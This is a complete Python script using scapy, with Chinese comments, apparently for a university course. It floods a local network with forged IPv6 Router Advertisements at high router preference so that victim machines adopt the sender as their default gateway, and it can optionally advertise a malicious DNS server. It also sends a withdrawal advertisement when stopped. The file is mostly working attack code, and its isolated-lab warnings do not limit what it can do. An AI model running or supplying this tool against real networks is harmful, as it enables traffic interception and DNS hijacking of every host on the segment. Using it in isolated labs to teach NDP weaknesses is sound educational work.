#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
rogue_ra.py — IPv6 Rogue Router Advertisement 示範發送器（課程專題用）

用途：在「完全隔離的實驗網段」裡，持續發出偽造的 Router Advertisement (ICMPv6 type 134)，
      讓同網段的受害 VM 誤把本機當成預設閘道（並可選擇塞入惡意 DNS）。
      這是 NDP 協定「沒有來源認證、信任任何 RA」設計缺陷的示範。
      停止時（Ctrl-C）會自動送出 lifetime=0 的撤回 RA，讓受害者立即恢復正常。

安全規範（務必遵守）：
  * 只在 VirtualBox 的 Internal Network / Host-only 等「對外隔離」網段執行。
  * 攻擊對象只能是你們自己、同組建立的受害 VM。
  * 不得在系上、宿舍、公司或任何真實網路執行。

需求：Linux + Python3 + scapy  (sudo pip install scapy)
執行：sudo python3 rogue_ra.py -i enp0s8 --prefix 2001:db8:1:: --rdnss 2001:db8:1:0:a00:27ff:feef:2ffc
"""

import argparse
import sys
import time

try:
    from scapy.all import (
        get_if_hwaddr, sendp, Ether, IPv6,
        ICMPv6ND_RA, ICMPv6NDOptSrcLLAddr, ICMPv6NDOptPrefixInfo,
        ICMPv6NDOptMTU, ICMPv6NDOptRDNSS,
    )
except ImportError:
    sys.exit("找不到 scapy，請先安裝：sudo pip install scapy")


def build_ra(iface, src_mac, prefix, plen, lifetime, rdnss):
    """組一個偽造 RA 封包。

    重點欄位：
      routerlifetime > 0  → 受害者把本機加為預設閘道；=0 則撤回（移除本機）
      prf = 1 (High)       → 路由器偏好設高，蓋過合法路由器
      prefixlen + prefix   → 提供 SLAAC 字首，受害者自動配位址
      RDNSS (可選)         → 連 DNS 伺服器都指向攻擊者
    """
    # 目的地：all-nodes 群播 ff02::1，同網段每台主機都會收到
    pkt = Ether(src=src_mac, dst="33:33:00:00:00:01")
    pkt /= IPv6(src="fe80::dead:beef", dst="ff02::1")
    pkt /= ICMPv6ND_RA(routerlifetime=lifetime, prf=1, M=0, O=0)
    pkt /= ICMPv6NDOptSrcLLAddr(lladdr=src_mac)
    pkt /= ICMPv6NDOptMTU(mtu=1500)
    pkt /= ICMPv6NDOptPrefixInfo(
        prefix=prefix, prefixlen=plen,
        L=1, A=1,                # on-link + 可做 SLAAC
        validlifetime=lifetime, preferredlifetime=lifetime,
    )
    if rdnss:
        pkt /= ICMPv6NDOptRDNSS(dns=[rdnss], lifetime=lifetime)
    return pkt


def main():
    ap = argparse.ArgumentParser(description="IPv6 Rogue RA 示範發送器（隔離實驗網段專用）")
    ap.add_argument("-i", "--iface", required=True, help="送出的網卡，例如 enp0s8")
    ap.add_argument("--prefix", default="2001:db8:aaaa::", help="廣播的 IPv6 字首")
    ap.add_argument("--plen", type=int, default=64, help="字首長度，預設 64")
    ap.add_argument("--lifetime", type=int, default=1800, help="Router Lifetime 秒數")
    ap.add_argument("--rdnss", default=None, help="（可選）惡意 DNS 伺服器位址")
    ap.add_argument("--interval", type=float, default=5.0, help="每幾秒重送一次")
    args = ap.parse_args()

    src_mac = get_if_hwaddr(args.iface)
    ra = build_ra(args.iface, src_mac, args.prefix, args.plen, args.lifetime, args.rdnss)

    print(f"[*] 介面 {args.iface}  來源 MAC {src_mac}")
    print(f"[*] 廣播字首 {args.prefix}/{args.plen}  lifetime {args.lifetime}s"
          + (f"  RDNSS {args.rdnss}" if args.rdnss else ""))
    print(f"[*] 每 {args.interval}s 送一次，Ctrl-C 停止（會自動撤回）。僅限隔離實驗網段！")
    n = 0
    try:
        while True:
            sendp(ra, iface=args.iface, verbose=False)
            n += 1
            print(f"\r[+] 已送出 {n} 個 RA", end="", flush=True)
            time.sleep(args.interval)
    except KeyboardInterrupt:
        print(f"\n[*] 送出撤回 RA (lifetime=0)，讓受害者立即移除本機路由…")
        withdraw = build_ra(args.iface, src_mac, args.prefix, args.plen, 0, args.rdnss)
        for _ in range(3):
            sendp(withdraw, iface=args.iface, verbose=False)
            time.sleep(0.5)
        print("[*] 已撤回，停止。")


if __name__ == "__main__":
    main()
